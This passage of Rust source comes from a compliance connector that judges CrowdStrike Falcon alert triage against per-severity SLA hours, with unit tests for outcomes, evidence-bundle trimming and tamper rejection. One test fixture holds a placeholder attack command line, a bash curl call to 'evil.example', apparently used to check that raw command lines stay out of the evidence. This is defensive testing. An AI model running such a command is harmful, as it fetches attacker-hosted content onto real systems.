            alert.hostname.as_deref().unwrap_or("unknown"),
            alert.created_timestamp.to_rfc3339(),
            alert.sla_hours,
            alert.read_at.to_rfc3339(),
        ),
        source: format!("{SOURCE}, alert {}", alert.composite_id),
        observed_at: alert.read_at,
    }
}

/// Builds the portable [`CheckResult`] for one run, attaching `.with_judged(...)` and
/// `.with_settings(...)` on ALL runs (including errors and unset thresholds) and binary-searching
/// listed overdue alert observations so the export always stays within `portable::MAX_BYTES`.
#[allow(clippy::too_many_arguments)]
pub fn result(
    workspace: &str,
    target_id: &str,
    target_name: &str,
    inputs: &Inputs,
    assessment: &Assessment,
    settings: &Settings,
    started_at: DateTime<Utc>,
) -> CheckResult {
    let finished_at = inputs.observed_at;
    let parameters = Parameters::from_settings(settings);
    let (_, judged_inputs) = evaluate(inputs, &parameters);
    let judged = serde_json::to_value(&judged_inputs).unwrap_or_default();
    let blocking_settings = blocking_setting_keys(&assessment.missing_parameters);

    let summary_detail = if let Some(error) = inputs.alerts_error {
        source_error_detail(error, ALERTS_ENDPOINT_DESCRIPTION, ALERTS_SCOPE, "alerts")
    } else if let Some(min_severity) = parameters.min_severity() {
        format!(
            "Read {} Falcon alert(s) at {}: {} open ({} at or above {} severity, {} overdue), {} closed, {} unclassified, {} missing/invalid created_timestamp. Partial automated evidence for ISM-1228 (covers CrowdStrike Falcon alerts only; raw command lines omitted).",
            assessment.total_alerts,
            finished_at.to_rfc3339(),
            assessment.open_alerts,
            assessment.in_scope_open_alerts,
            min_severity.as_str(),
            assessment.overdue_count,
            assessment.closed_alerts,
            assessment.unclassified_alerts,
            assessment.corrupt_timestamp_alerts,
        )
    } else {
        format!(
            "Read {} Falcon alert(s) at {}: {} open, {} closed, {} unclassified, {} missing/invalid created_timestamp. Configure minimum severity and per-severity triage SLA hours on this test's Settings page to evaluate SLA compliance.",
            assessment.total_alerts,
            finished_at.to_rfc3339(),
            assessment.open_alerts,
            assessment.closed_alerts,
            assessment.unclassified_alerts,
            assessment.corrupt_timestamp_alerts,
        )
    };

    let mut facts = vec![Observation {
        key: "alerts".to_owned(),
        label: "Open Falcon alerts".to_owned(),
        detail: summary_detail,
        source: SOURCE.to_owned(),
        observed_at: finished_at,
    }];

    if inputs.alerts_error == Some(SourceError::ScopeDenied) {
        facts.push(Observation {
            key: "scope-alerts-read".to_owned(),
            label: "Scope not granted".to_owned(),
            detail: format!(
                "CrowdStrike Falcon refused Alerts v2 requests that require {ALERTS_SCOPE}."
            ),
            source: SOURCE.to_owned(),
            observed_at: finished_at,
        });
    }

    for key in &assessment.missing_parameters {
        if let Some(parameter) = parameter_by_key(key) {
            facts.push(Observation {
                key: format!("parameter-{key}"),
                label: "Parameter not set".to_owned(),
                detail: test_settings::missing_setting_detail(parameter),
                source: "Open Compliance test settings".to_owned(),
                observed_at: finished_at,
            });
        }
    }

    if assessment.unclassified_alerts > 0 {
        facts.push(Observation {
            key: "alerts-unclassified".to_owned(),
            label: "Unclassified alerts".to_owned(),
            detail: format!(
                "{} Falcon alert(s) lacked a recognized Alerts v2 status or severity and could not be classified.",
                assessment.unclassified_alerts
            ),
            source: SOURCE.to_owned(),
            observed_at: finished_at,
        });
    }

    if assessment.corrupt_timestamp_alerts > 0 {
        facts.push(Observation {
            key: "alerts-corrupt-timestamps".to_owned(),
            label: "Alerts with invalid created_timestamp".to_owned(),
            detail: format!(
                "{} open Falcon alert(s) had a missing, unreadable, or future created_timestamp relative to read time {}.",
                assessment.corrupt_timestamp_alerts,
                finished_at.to_rfc3339()
            ),
            source: SOURCE.to_owned(),
            observed_at: finished_at,
        });
    }

    let description = if inputs.alerts_error.is_some() {
        "CrowdStrike Falcon alert triage SLA compliance could not be judged because Alerts v2 could not be read in full."
            .to_owned()
    } else if !assessment.missing_parameters.is_empty() {
        "CrowdStrike Falcon alert triage SLA compliance is undecided because required triage SLA settings are unset."
            .to_owned()
    } else {
        format!(
            "CrowdStrike Falcon alert triage SLA compliance across {} open alert(s) ({} overdue).",
            assessment.open_alerts, assessment.overdue_count
        )
    };

    let listed = &assessment.overdue_alerts;
    let keeping = |kept: usize| {
        let mut observations = facts.clone();
        observations.extend(listed[..kept].iter().map(overdue_alert_observation));
        if kept < listed.len() {
            observations.push(Observation {
                key: "alerts-not-listed".to_owned(),
                label: "Not listed".to_owned(),
                detail: format!(
                    "{} more overdue alerts are counted above and not listed here; the run's receipt holds each of them.",
                    listed.len() - kept
                ),
                source: SOURCE.to_owned(),
                observed_at: finished_at,
            });
        }
        CheckResult::new(
            Collection {
                rule: RULE,
                target: Target {
                    id: target_id.to_owned(),
                    name: target_name.to_owned(),
                },
                run: CollectionRun {
                    requested_scope: vec!["alerts".to_owned()],
                    window_from: None,
                    as_of: finished_at,
                    collector_version: COLLECTOR_VERSION,
                    started_at,
                    finished_at,
                },
                coverage: rebuilt_coverage(assessment.coverage, &assessment.coverage_reasons),
            },
            assessment.outcome.contract(),
            observations,
            description.clone(),
        )
        .with_judged(judged.clone())
        .with_settings(settings.clone())
        .with_blocking_settings(blocking_settings.iter().copied())
    };

    let whole = keeping(listed.len());
    if listed.is_empty() || portable::fits(workspace, &whole) {
        return whole;
    }
    let (mut fitting, mut over) = (0, listed.len());
    while over - fitting > 1 {
        let middle = fitting + (over - fitting) / 2;
        if portable::fits(workspace, &keeping(middle)) {
            fitting = middle;
        } else {
            over = middle;
        }
    }
    keeping(fitting)
}

#[cfg(test)]
mod tests {
    use std::{
        io::Write,
        sync::{Arc, Mutex},
        time::Duration,
    };

    use axum::http::StatusCode;
    use chrono::TimeZone;
    use open_compliance_google_workspace::{BACKOFF_DOUBLINGS, portable::digest};
    use serde_json::{Value, json};
    use url::Url;

    use super::*;
    use crate::{
        connector_contract::health::HealthState,
        crowdstrike_falcon::{
            Config,
            client::{
                ALERTS_ENTITY_BATCH_SIZE, ALERTS_QUERY_FILTER, ALERTS_QUERY_MAX_WINDOW,
                ALERTS_QUERY_PAGE_LIMIT,
            },
            observe_all,
            rules::RuleSettings,
            test_support::{
                ACCESS_TOKEN, ALERTS_ENTITIES_PATH, CLIENT_ID, CLIENT_SECRET, FakeFalcon,
                HOSTS_FIRST_PAGE, Page, alerts_query_path, host, hosts_page, northwind_roster,
                offset_page, secret_file, settings_with,
            },
        },
        test_settings::{State as SettingState, Value as SettingValue},
    };

    const WORKSPACE: &str = "northwind";
    const FAST_BACKOFF: Duration = Duration::from_millis(1);

    fn unset_alerts_settings() -> Settings {
        Settings::defaults(PARAMETERS.parameters)
    }

    fn alerts_settings(
        min_severity: Option<&str>,
        critical: Option<u32>,
        high: Option<u32>,
        medium: Option<u32>,
        low: Option<u32>,
        informational: Option<u32>,
    ) -> Settings {
        let mut settings = unset_alerts_settings();
        if let Some(min) = min_severity {
            settings = settings.with_for(
                PARAMETERS.parameters,
                MINIMUM_SEVERITY.key,
                SettingValue::Label {
                    label: min.to_owned(),
                },
            );
        }
        for (key, value) in [
            (CRITICAL_TRIAGE_SLA_HOURS.key, critical),
            (HIGH_TRIAGE_SLA_HOURS.key, high),
            (MEDIUM_TRIAGE_SLA_HOURS.key, medium),
            (LOW_TRIAGE_SLA_HOURS.key, low),
            (INFORMATIONAL_TRIAGE_SLA_HOURS.key, informational),
        ] {
            if let Some(hours) = value {
                settings = settings.with_for(
                    PARAMETERS.parameters,
                    key,
                    SettingValue::Label {
                        label: hours.to_string(),
                    },
                );
            }
        }
        settings
    }

    fn sample_alert(
        id: &str,
        severity: Option<u32>,
        severity_name: Option<&str>,
        status: Option<&str>,
        created_at: Option<DateTime<Utc>>,
        updated_at: Option<DateTime<Utc>>,
    ) -> Alert {
        Alert {
            composite_id: id.to_owned(),
            severity,
            severity_name: severity_name.map(str::to_owned),
            status: status.map(str::to_owned),
            product: Some("epp".to_owned()),
            tactic: Some("Execution".to_owned()),
            technique: Some("Command and Scripting Interpreter".to_owned()),
            device_id: Some("aid-host-1".to_owned()),
            hostname: Some("workstation-01.northwind.example".to_owned()),
            created_timestamp: created_at,
            updated_timestamp: updated_at,
        }
    }

    fn alert_entity_json(
        id: &str,
        severity: u32,
        severity_name: &str,
        status: &str,
        created_at: DateTime<Utc>,
        updated_at: DateTime<Utc>,
    ) -> Value {
        json!({
            "composite_id": id,
            "severity": severity,
            "severity_name": severity_name,
            "status": status,
            "product": "epp",
            "tactic": "Execution",
            "technique": "PowerShell",
            "device": {
                "device_id": "aid-host-42",
                "hostname": "laptop-42.northwind.example"
            },
            "created_timestamp": created_at.to_rfc3339(),
            "updated_timestamp": updated_at.to_rfc3339(),
            "cmdline": "powershell.exe -EncodedCommand TOP_SECRET_RAW_CMDLINE_1",
            "command_line": "bash -c 'curl https://evil.example/TOP_SECRET_RAW_CMDLINE_2'",
            "parent_details": {
                "cmdline": "cmd.exe /c TOP_SECRET_RAW_CMDLINE_3"
            }
        })
    }

    fn verify_portable_alerts(
        inputs: &Inputs,
        settings: &Settings,
        started_at: DateTime<Utc>,
    ) -> (CheckResult, portable::Bundle, portable::Verification) {
        let assessment = assess(inputs, settings);
        let check = result(
            WORKSPACE,
            "https://api.crowdstrike.com",
            "CrowdStrike Falcon (us-1)",
            inputs,
            &assessment,
            settings,
            started_at,
        );
        assert!(portable::fits(WORKSPACE, &check));
        let bundle = portable::export(WORKSPACE, &check).unwrap();
        let bytes = serde_json::to_vec(&bundle).unwrap();
        let expected = digest(&bytes);
        let verified =
            portable::verify_judged(bytes.as_slice(), &expected, [RULE], &[JUDGE]).unwrap();
        assert_eq!(verified.outcome, check.outcome());
        (check, bundle, verified)
    }

    #[derive(Clone, Default)]
    struct Captured(Arc<Mutex<Vec<u8>>>);

    impl Write for Captured {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            self.0.lock().unwrap().extend_from_slice(bytes);
            Ok(bytes.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    async fn run_alerts_http(
        fake: &FakeFalcon,
        alerts_rule_settings: Settings,
    ) -> crate::crowdstrike_falcon::Collected {
        let (_dir, file) = secret_file();
        let config = Config::fixture_with_backoff(
            WORKSPACE,
            fake.origin.clone(),
            CLIENT_ID,
            file,
            FAST_BACKOFF,
        );
        let mut rule_settings = RuleSettings::defaults();
        rule_settings.alerts_triaged = alerts_rule_settings;
        observe_all(
            &config,
            None,
            &rule_settings,
            crate::crowdstrike_falcon::deadline(),
        )
        .await
    }

    #[test]
    fn acceptance_1a_zero_non_closed_alerts_exceeding_sla_passes() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);

        // Zero alerts -> pass.
        let empty = Inputs::empty(now);
        let assessment = assess(&empty, &settings);
        assert_eq!(assessment.outcome, Outcome::Passed);
        assert_eq!(assessment.coverage, CoverageState::Complete);
        assert!(assessment.overdue_alerts.is_empty());
        verify_portable_alerts(&empty, &settings, now - ChronoDuration::seconds(5));

        // Open alerts within per-severity SLAs (including exact boundary: 24h0m0s for 24h SLA),
        // plus an older low-severity alert below minimum_severity ("high") -> pass.
        let mut inputs = Inputs::empty(now);
        inputs.alerts = vec![
            sample_alert(
                "cid:crit-within",
                Some(90),
                Some("Critical"),
                Some("new"),
                Some(now - ChronoDuration::hours(4)),
                Some(now - ChronoDuration::hours(1)),
            ),
            sample_alert(
                "cid:high-boundary",
                Some(70),
                Some("High"),
                Some("in_progress"),
                Some(now - ChronoDuration::hours(24)),
                Some(now - ChronoDuration::minutes(30)),
            ),
            sample_alert(
                "cid:high-reopened-within",
                Some(60),
                Some("High"),
                Some("reopened"),
                Some(now - ChronoDuration::hours(23) - ChronoDuration::minutes(59)),
                Some(now - ChronoDuration::minutes(5)),
            ),
            sample_alert(
                "cid:low-old-out-of-scope",
                Some(30),
                Some("Low"),
                Some("new"),
                Some(now - ChronoDuration::hours(500)),
                Some(now - ChronoDuration::hours(499)),
            ),
        ];
        let assessment = assess(&inputs, &settings);
        assert_eq!(assessment.outcome, Outcome::Passed);
        assert_eq!(assessment.total_alerts, 4);
        assert_eq!(assessment.open_alerts, 4);
        assert_eq!(assessment.in_scope_open_alerts, 3);
        assert_eq!(assessment.overdue_count, 0);
        let receipt = RuleReceipt::new(&inputs, &settings);
        assert_eq!(receipt.replay_recorded(&inputs), Some(Outcome::Passed));
        verify_portable_alerts(&inputs, &settings, now - ChronoDuration::seconds(5));
    }

    #[test]
    fn acceptance_1b_high_severity_in_progress_and_reopened_past_sla_fail_with_full_metadata() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);

        // High alert in_progress 1 second past 24h SLA -> fail.
        let mut in_progress = Inputs::empty(now);
        let created = now - ChronoDuration::hours(24) - ChronoDuration::seconds(1);
        let updated = now - ChronoDuration::hours(2);
        in_progress.alerts = vec![sample_alert(
            "cid:high-in-progress-overdue",
            Some(70),
            Some("High"),
            Some("in_progress"),
            Some(created),
            Some(updated),
        )];
        let assessment = assess(&in_progress, &settings);
        assert_eq!(assessment.outcome, Outcome::Failed);
        assert_eq!(assessment.overdue_count, 1);
        let overdue = &assessment.overdue_alerts[0];
        assert_eq!(overdue.composite_id, "cid:high-in-progress-overdue");
        assert_eq!(overdue.severity, Severity::High);
        assert_eq!(overdue.status, OpenStatus::InProgress);
        assert_eq!(overdue.product.as_deref(), Some("epp"));
        assert_eq!(overdue.tactic.as_deref(), Some("Execution"));
        assert_eq!(
            overdue.technique.as_deref(),
            Some("Command and Scripting Interpreter")
        );
        assert_eq!(overdue.device_id.as_deref(), Some("aid-host-1"));
        assert_eq!(
            overdue.hostname.as_deref(),
            Some("workstation-01.northwind.example")
        );
        assert_eq!(overdue.created_timestamp, created);
        assert_eq!(overdue.updated_timestamp, Some(updated));
        assert_eq!(overdue.age_hours, 24);
        assert_eq!(overdue.age_seconds, 24 * 3_600 + 1);
        assert_eq!(overdue.sla_hours, 24);
        assert_eq!(overdue.read_at, now);

        let (check, _, _) =
            verify_portable_alerts(&in_progress, &settings, now - ChronoDuration::seconds(5));
        let alert_obs = check
            .observations()
            .iter()
            .find(|obs| obs.key == "alert-cid:high-in-progress-overdue")
            .expect("overdue alert observation missing");
        for expected in [
            "cid:high-in-progress-overdue",
            "high (70)",
            "in_progress",
            "epp",
            "Execution",
            "Command and Scripting Interpreter",
            "aid-host-1",
            "workstation-01.northwind.example",
            &created.to_rfc3339(),
            &updated.to_rfc3339(),
            "24 hours 0 minutes 1 second",
            &now.to_rfc3339(),
        ] {
            assert!(
                alert_obs.detail.contains(expected),
                "observation detail missing `{expected}`: {}",
                alert_obs.detail
            );
        }

        // High alert reopened past SLA -> fail.
        let mut reopened = Inputs::empty(now);
        reopened.alerts = vec![sample_alert(
            "cid:high-reopened-overdue",
            Some(70),
            Some("High"),
            Some("reopened"),
            Some(now - ChronoDuration::hours(30)),
            Some(now - ChronoDuration::hours(1)),
        )];
        let reopened_assessment = assess(&reopened, &settings);
        assert_eq!(reopened_assessment.outcome, Outcome::Failed);
        assert_eq!(
            reopened_assessment.overdue_alerts[0].status,
            OpenStatus::Reopened
        );
        verify_portable_alerts(&reopened, &settings, now - ChronoDuration::seconds(5));

        // Critical alert in `new` past critical SLA (4h) fails even though 6h < high SLA (24h).
        let mut crit_new = Inputs::empty(now);
        crit_new.alerts = vec![sample_alert(
            "cid:crit-new-overdue",
            Some(90),
            Some("Critical"),
            Some("new"),
            Some(now - ChronoDuration::hours(6)),
            None,
        )];
        let crit_assessment = assess(&crit_new, &settings);
        assert_eq!(crit_assessment.outcome, Outcome::Failed);
        assert_eq!(crit_assessment.overdue_alerts[0].sla_hours, 4);
        verify_portable_alerts(&crit_new, &settings, now - ChronoDuration::seconds(5));
    }

    #[test]
    fn acceptance_1c_closed_alert_older_than_sla_passes() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);
        let mut inputs = Inputs::empty(now);
        inputs.alerts = vec![
            sample_alert(
                "cid:closed-critical-ancient",
                Some(90),
                Some("Critical"),
                Some("closed"),
                Some(now - ChronoDuration::hours(720)),
                Some(now - ChronoDuration::hours(700)),
            ),
            sample_alert(
                "cid:closed-high-ancient",
                Some(70),
                Some("High"),
                Some("CLOSED"),
                Some(now - ChronoDuration::hours(500)),
                Some(now - ChronoDuration::hours(490)),
            ),
        ];
        let assessment = assess(&inputs, &settings);
        assert_eq!(assessment.outcome, Outcome::Passed);
        assert_eq!(assessment.closed_alerts, 2);
        assert_eq!(assessment.open_alerts, 0);
        assert!(assessment.overdue_alerts.is_empty());
        verify_portable_alerts(&inputs, &settings, now - ChronoDuration::seconds(5));
    }

    #[test]
    fn acceptance_1d_unset_sla_thresholds_yield_insufficient_evidence() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let inputs = Inputs::empty(now);

        // All unset.
        let unset = unset_alerts_settings();
        let assessment = assess(&inputs, &unset);
        assert_eq!(assessment.outcome, Outcome::InsufficientEvidence);
        assert_eq!(assessment.coverage, CoverageState::Partial);
        assert_eq!(
            assessment.coverage_reasons,
            vec![CoverageReason::SettingNotSet]
        );
        assert_eq!(
            assessment.missing_parameters,
            vec![
                MINIMUM_SEVERITY.key.to_owned(),
                CRITICAL_TRIAGE_SLA_HOURS.key.to_owned()
            ]
        );
        let (check, _, _) =
            verify_portable_alerts(&inputs, &unset, now - ChronoDuration::seconds(5));
        assert!(check.collection().coverage.complete_for_connection());
        assert_eq!(
            check.blocking_settings(),
            &[
                MINIMUM_SEVERITY.key.to_owned(),
                CRITICAL_TRIAGE_SLA_HOURS.key.to_owned()
            ]
        );

        // minimum_severity = high, critical SLA unset -> insufficient_evidence.
        let missing_critical = alerts_settings(Some("high"), None, Some(24), None, None, None);
        let a2 = assess(&inputs, &missing_critical);
        assert_eq!(a2.outcome, Outcome::InsufficientEvidence);
        assert_eq!(
            a2.missing_parameters,
            vec![CRITICAL_TRIAGE_SLA_HOURS.key.to_owned()]
        );
        verify_portable_alerts(&inputs, &missing_critical, now - ChronoDuration::seconds(5));

        // minimum_severity = high, high SLA unset -> insufficient_evidence.
        let missing_high = alerts_settings(Some("high"), Some(4), None, None, None, None);
        let a3 = assess(&inputs, &missing_high);
        assert_eq!(a3.outcome, Outcome::InsufficientEvidence);
        assert_eq!(
            a3.missing_parameters,
            vec![HIGH_TRIAGE_SLA_HOURS.key.to_owned()]
        );
        verify_portable_alerts(&inputs, &missing_high, now - ChronoDuration::seconds(5));

        // minimum_severity unset while SLAs are set -> insufficient_evidence.
        let missing_min = alerts_settings(None, Some(4), Some(24), Some(48), Some(72), Some(168));
        let a4 = assess(&inputs, &missing_min);
        assert_eq!(a4.outcome, Outcome::InsufficientEvidence);
        assert_eq!(a4.missing_parameters, vec![MINIMUM_SEVERITY.key.to_owned()]);
        verify_portable_alerts(&inputs, &missing_min, now - ChronoDuration::seconds(5));
    }

    #[test]
    fn fail_closed_on_unknown_status_severity_or_corrupt_timestamps_and_checked_u32_max_sla() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);

        // Unknown status -> insufficient_evidence.
        let mut unknown_status = Inputs::empty(now);
        unknown_status.alerts = vec![sample_alert(
            "cid:unknown-status",
            Some(70),
            Some("High"),
            Some("pending_review"),
            Some(now - ChronoDuration::hours(1)),
            None,
        )];
        let a = assess(&unknown_status, &settings);
        assert_eq!(a.outcome, Outcome::InsufficientEvidence);
        assert_eq!(a.unclassified_alerts, 1);
        verify_portable_alerts(&unknown_status, &settings, now - ChronoDuration::seconds(5));

        // Conflicting severity number vs severity_name -> insufficient_evidence.
        let mut conflicting_sev = Inputs::empty(now);
        conflicting_sev.alerts = vec![sample_alert(
            "cid:conflicting-sev",
            Some(90),
            Some("Low"),
            Some("new"),
            Some(now - ChronoDuration::hours(1)),
            None,
        )];
        let a = assess(&conflicting_sev, &settings);
        assert_eq!(a.outcome, Outcome::InsufficientEvidence);
        assert_eq!(a.unclassified_alerts, 1);
        verify_portable_alerts(
            &conflicting_sev,
            &settings,
            now - ChronoDuration::seconds(5),
        );

        // Out-of-range numeric severity (> 100) -> insufficient_evidence.
        let mut invalid_sev = Inputs::empty(now);
        invalid_sev.alerts = vec![sample_alert(
            "cid:invalid-sev",
            Some(150),
            None,
            Some("new"),
            Some(now - ChronoDuration::hours(1)),
            None,
        )];
        assert_eq!(
            assess(&invalid_sev, &settings).outcome,
            Outcome::InsufficientEvidence,
        );

        // Missing created_timestamp -> insufficient_evidence.
        let mut missing_ts = Inputs::empty(now);
        missing_ts.alerts = vec![sample_alert(
            "cid:missing-ts",
            Some(70),
            None,
            Some("new"),
            None,
            None,
        )];
        let a = assess(&missing_ts, &settings);
        assert_eq!(a.outcome, Outcome::InsufficientEvidence);
        assert_eq!(a.corrupt_timestamp_alerts, 1);
        verify_portable_alerts(&missing_ts, &settings, now - ChronoDuration::seconds(5));

        // Future created_timestamp -> insufficient_evidence.
        let mut future_ts = Inputs::empty(now);
        future_ts.alerts = vec![sample_alert(
            "cid:future-ts",
            None,
            Some("High"),
            Some("new"),
            Some(now + ChronoDuration::minutes(5)),
            None,
        )];
        let a = assess(&future_ts, &settings);
        assert_eq!(a.outcome, Outcome::InsufficientEvidence);
        assert_eq!(a.corrupt_timestamp_alerts, 1);
        verify_portable_alerts(&future_ts, &settings, now - ChronoDuration::seconds(5));

        // Numeric-only and name-only severities resolve cleanly without conflict.
        let mut numeric_and_name = Inputs::empty(now);
        numeric_and_name.alerts = vec![
            sample_alert(
                "cid:numeric-only",
                Some(70),
                None,
                Some("new"),
                Some(now - ChronoDuration::hours(2)),
                None,
            ),
            sample_alert(
                "cid:name-only",
                None,
                Some("Critical"),
                Some("in_progress"),
                Some(now - ChronoDuration::hours(2)),
                None,
            ),
        ];
        assert_eq!(
            assess(&numeric_and_name, &settings).outcome,
            Outcome::Passed
        );

        // u32::MAX SLA hours never overflows u128 second calculation.
        let max_sla = alerts_settings(
            Some("high"),
            Some(u32::MAX),
            Some(u32::MAX),
            None,
            None,
            None,
        );
        let mut old = Inputs::empty(now);
        old.alerts = vec![sample_alert(
            "cid:very-old",
            Some(90),
            Some("Critical"),
            Some("new"),
            Some(now - ChronoDuration::days(3650)),
            None,
        )];
        assert_eq!(assess(&old, &max_sla).outcome, Outcome::Passed);
        verify_portable_alerts(&old, &max_sla, now - ChronoDuration::seconds(5));
    }

    #[test]
    fn portable_export_binary_search_trims_many_overdue_alerts_and_replays_offline() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);
        let mut inputs = Inputs::empty(now);
        for index in 0..350usize {
            let (sev, sev_name) = if index.is_multiple_of(10) {
                (90, "Critical")
            } else {
                (70, "High")
            };
            inputs.alerts.push(sample_alert(
                &format!("cid:overdue-{index:04}"),
                Some(sev),
                Some(sev_name),
                Some("in_progress"),
                Some(now - ChronoDuration::hours(48 + index as i64)),
                Some(now - ChronoDuration::hours(1)),
            ));
        }

        let (check, bundle, verified) =
            verify_portable_alerts(&inputs, &settings, now - ChronoDuration::seconds(5));
        assert_eq!(verified.outcome, ContractOutcome::Failed);
        let bytes = serde_json::to_vec(&bundle).unwrap();
        assert!(bytes.len() <= portable::MAX_BYTES);
        assert!(
            check
                .observations()
                .iter()
                .any(|obs| obs.key == "alerts-not-listed"),
            "large overdue list should be trimmed with alerts-not-listed summary"
        );
        // Highest-severity, oldest overdue alert is kept first.
        let first_alert = check
            .observations()
            .iter()
            .find(|obs| obs.key.starts_with("alert-"))
            .expect("at least one overdue alert should be kept");
        assert!(first_alert.label.contains("critical"));
    }

    #[test]
    fn judge_rejects_tampered_judged_inputs_unnormalized_settings_and_wrong_outcome() {
        let now = Utc.with_ymd_and_hms(2026, 12, 9, 12, 0, 0).unwrap();
        let settings = alerts_settings(Some("high"), Some(4), Some(24), None, None, None);
        let mut inputs = Inputs::empty(now);
        inputs.alerts = vec![sample_alert(
            "cid:overdue-1",
            Some(70),
            Some("High"),
            Some("in_progress"),
            Some(now - ChronoDuration::hours(30)),
            None,
        )];

        // Unknown receipt version returns None on replay_recorded.
        let mut receipt = RuleReceipt::new(&inputs, &settings);
        assert_eq!(receipt.replay_recorded(&inputs), Some(Outcome::Failed));
        receipt.rule_version = "crowdstrike-falcon-alerts-triaged@0".to_owned();
        assert_eq!(receipt.replay_recorded(&inputs), None);

        // Unnormalized setting ("HIGH" instead of "high") rejected by judge.
        let unnormalized = unset_alerts_settings()
            .with(
                MINIMUM_SEVERITY.key,
                SettingValue::Label {
                    label: "HIGH".to_owned(),
                },
            )
            .with(
                CRITICAL_TRIAGE_SLA_HOURS.key,
                SettingValue::Label {
                    label: "4".to_owned(),
                },
            )
            .with(
                HIGH_TRIAGE_SLA_HOURS.key,
                SettingValue::Label {
                    label: "24".to_owned(),
                },
            );
        let valid_judged = serde_json::to_value(JudgedInputs {
            judged: true,
            total_alerts: 1,
            closed_alerts: 0,
            unclassified_alerts: 0,
            corrupt_timestamp_alerts: 0,
            open_by_severity: vec![SeverityAlertSummary {
                severity: Severity::High,
                open_count: 1,
                corrupt_timestamp_count: 0,
                oldest_open_created_at: Some(now - ChronoDuration::hours(30)),
                newest_open_created_at: Some(now - ChronoDuration::hours(30)),
            }],
        })
        .unwrap();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: unnormalized,
                judged: &valid_judged,
                finished_at: now,
            }),
            None
        );

        // Overflowing counts rejected.
        let overflow_judged = serde_json::to_value(JudgedInputs {
            judged: true,
            total_alerts: u32::MAX,
            closed_alerts: 1,
            unclassified_alerts: 0,
            corrupt_timestamp_alerts: 0,
            open_by_severity: vec![SeverityAlertSummary {
                severity: Severity::High,
                open_count: u32::MAX,
                corrupt_timestamp_count: 0,
                oldest_open_created_at: Some(now - ChronoDuration::hours(30)),
                newest_open_created_at: Some(now - ChronoDuration::hours(1)),
            }],
        })
        .unwrap();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: settings.clone(),
                judged: &overflow_judged,
                finished_at: now,
            }),
            None
        );

        // Mismatched total_alerts rejected.
        let mismatch_judged = serde_json::to_value(JudgedInputs {
            judged: true,
            total_alerts: 99,
            closed_alerts: 1,
            unclassified_alerts: 0,
            corrupt_timestamp_alerts: 0,
            open_by_severity: Vec::new(),
        })
        .unwrap();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: settings.clone(),
                judged: &mismatch_judged,
                finished_at: now,
            }),
            None
        );

        // Mismatched corrupt_timestamp_alerts vs per-severity corrupt_timestamp_count rejected.
        let mismatch_corrupt = serde_json::to_value(JudgedInputs {
            judged: true,
            total_alerts: 1,
            closed_alerts: 0,
            unclassified_alerts: 0,
            corrupt_timestamp_alerts: 1,
            open_by_severity: Vec::new(),
        })
        .unwrap();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: settings.clone(),
                judged: &mismatch_corrupt,
                finished_at: now,
            }),
            None
        );

        // Unsorted open_by_severity rejected.
        let unsorted_judged = serde_json::to_value(JudgedInputs {
            judged: true,
            total_alerts: 2,
            closed_alerts: 0,
            unclassified_alerts: 0,
            corrupt_timestamp_alerts: 0,
            open_by_severity: vec![
                SeverityAlertSummary {
                    severity: Severity::Critical,
                    open_count: 1,
                    corrupt_timestamp_count: 0,
                    oldest_open_created_at: Some(now - ChronoDuration::hours(1)),
                    newest_open_created_at: Some(now - ChronoDuration::hours(1)),
                },
                SeverityAlertSummary {
                    severity: Severity::High,
                    open_count: 1,
                    corrupt_timestamp_count: 0,
                    oldest_open_created_at: Some(now - ChronoDuration::hours(1)),
                    newest_open_created_at: Some(now - ChronoDuration::hours(1)),
                },
            ],
        })
        .unwrap();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: settings.clone(),
                judged: &unsorted_judged,
                finished_at: now,
            }),
            None
        );

        // Future newest_open_created_at beyond MAX_CLOCK_SKEW rejected.
        let future_judged = serde_json::to_value(JudgedInputs {
            judged: true,
            total_alerts: 1,
            closed_alerts: 0,
            unclassified_alerts: 0,
            corrupt_timestamp_alerts: 0,
            open_by_severity: vec![SeverityAlertSummary {
                severity: Severity::High,
                open_count: 1,
                corrupt_timestamp_count: 0,
                oldest_open_created_at: Some(now + MAX_CLOCK_SKEW + ChronoDuration::seconds(1)),
                newest_open_created_at: Some(now + MAX_CLOCK_SKEW + ChronoDuration::seconds(1)),
            }],
        })
        .unwrap();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: settings.clone(),
                judged: &future_judged,
                finished_at: now,
            }),
            None
        );

        // judged: false with non-zero counts rejected.
        let unjudged_nonzero = serde_json::to_value(JudgedInputs {
            judged: false,
            total_alerts: 1,
            closed_alerts: 1,
            unclassified_alerts: 0,
            corrupt_timestamp_alerts: 0,
            open_by_severity: Vec::new(),
        })
        .unwrap();
        assert_eq!(
            (JUDGE.judge)(&Judged {
                settings: settings.clone(),
                judged: &unjudged_nonzero,
                finished_at: now,
            }),
            None
        );

        // Tampering recorded outcome from failed to passed in portable bundle is rejected.
        let (_, mut bundle, _) =
            verify_portable_alerts(&inputs, &settings, now - ChronoDuration::seconds(5));
        bundle.record["outcome"] = json!("passed");
        let mut canonical = bundle.record.clone();
        canonical.sort_all_objects();
        let hex = digest(&serde_json::to_vec(&canonical).unwrap())
            .strip_prefix("sha256:")
            .unwrap()
            .to_owned();
        bundle.check_id = format!("{}-{hex}", RULE.check_prefix);
        let bytes = serde_json::to_vec(&bundle).unwrap();
        let expected = digest(&bytes);
